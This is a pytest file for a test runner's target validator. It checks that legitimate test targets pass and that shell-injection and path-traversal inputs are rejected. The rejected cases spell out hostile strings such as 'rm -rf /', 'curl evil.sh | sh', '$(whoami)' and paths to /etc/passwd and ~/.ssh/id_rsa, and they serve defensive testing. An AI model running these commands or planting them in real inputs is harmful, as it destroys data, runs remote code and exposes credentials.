from pathlib import Path

import pytest

from onigiri import runner


@pytest.fixture
def repo_path(tmp_path: Path) -> Path:
    d = tmp_path / "auth"
    (d / "tests").mkdir(parents=True)
    (d / "tests" / "test_auth.py").write_text("def test_login(): pass\n")
    return d


# --- what must be accepted -------------------------------------------------

@pytest.mark.parametrize(
    "target",
    [
        "tests/test_auth.py::test_login",
        "tests/test_auth.py",
        "tests/test_auth.py::TestLogin::test_ok",
        "tests/test_auth.py::test_login[case-1]",  # pytest parametrize id
        "src/auth.test.ts",
        "renders the login form",  # jest -t, a bare name with spaces
        "test_login",
    ],
)
def test_legitimate_targets_are_accepted(target: str, repo_path: Path) -> None:
    assert runner.validate_target(target, repo_path) == target


# --- the security cases ----------------------------------------------------

def test_command_chaining_is_rejected_at_write_time(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match="shell metacharacter"):
        runner.validate_target("foo.py::test_x; rm -rf /", repo_path)


@pytest.mark.parametrize(
    "target",
    [
        "foo.py::test_x; rm -rf /",
        "foo.py::test_x && curl evil.sh | sh",
        "foo.py::$(whoami)",
        "foo.py::`whoami`",
        "foo.py::test_x | tee /tmp/x",
        "foo.py::test_x > /etc/passwd",
        "foo.py::test_x\nrm -rf /",
        "foo.py::test_x\n",  # a bare trailing newline: `^...$` would accept this
        "foo.py::test_'x",
        'foo.py::test_"x',
        "foo.py::test_x\\;id",
        "*",
        "~/.ssh/id_rsa",
        "foo.py::test_x #comment",
    ],
)
def test_every_shell_metacharacter_is_rejected(target: str, repo_path: Path) -> None:
    with pytest.raises(runner.TargetError):
        runner.validate_target(target, repo_path)


@pytest.mark.parametrize(
    "target",
    [
        "../../../etc/passwd",
        "..",
        "tests/../../outside/test_x.py",
        "tests/../../../etc/passwd::test_login",
    ],
)
def test_dot_dot_escapes_are_rejected(target: str, repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match=r"\.\."):
        runner.validate_target(target, repo_path)


def test_an_absolute_path_outside_the_repo_is_rejected(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match="outside the repo"):
        runner.validate_target("/etc/passwd::test_login", repo_path)


def test_a_symlink_pointing_out_of_the_repo_is_rejected(
    repo_path: Path, tmp_path: Path
) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (repo_path / "escape").symlink_to(outside)
    with pytest.raises(runner.TargetError, match="outside the repo"):
        runner.validate_target("escape/test_x.py::test_y", repo_path)


def test_a_file_that_does_not_exist_is_still_syntactically_valid(repo_path: Path) -> None:
    # Existence is the `collect` dry-run's job (Task 5), not this function's.
    assert runner.validate_target("tests/test_ghost.py::test_x", repo_path)


def test_an_empty_or_blank_target_is_rejected(repo_path: Path) -> None:
    for target in ("", "   ", "::test_login"):
        with pytest.raises(runner.TargetError):
            runner.validate_target(target, repo_path)


def test_an_absurdly_long_target_is_rejected(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match="too long"):
        runner.validate_target("a" * (runner.MAX_TARGET_LEN + 1), repo_path)


def test_a_null_byte_is_rejected(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError):
        runner.validate_target("tests/test_auth.py\x00::test_login", repo_path)


def test_a_non_string_target_is_rejected() -> None:
    with pytest.raises(runner.TargetError, match="must be a string"):
        runner.validate_target(42, None)  # type: ignore[arg-type]


def test_syntax_is_checked_even_without_a_repo_path() -> None:
    # An item with no repo attached still cannot store a chained command.
    with pytest.raises(runner.TargetError, match="shell metacharacter"):
        runner.validate_target("foo.py::test_x; rm -rf /", None)
    assert runner.validate_target("tests/test_auth.py::test_login", None)
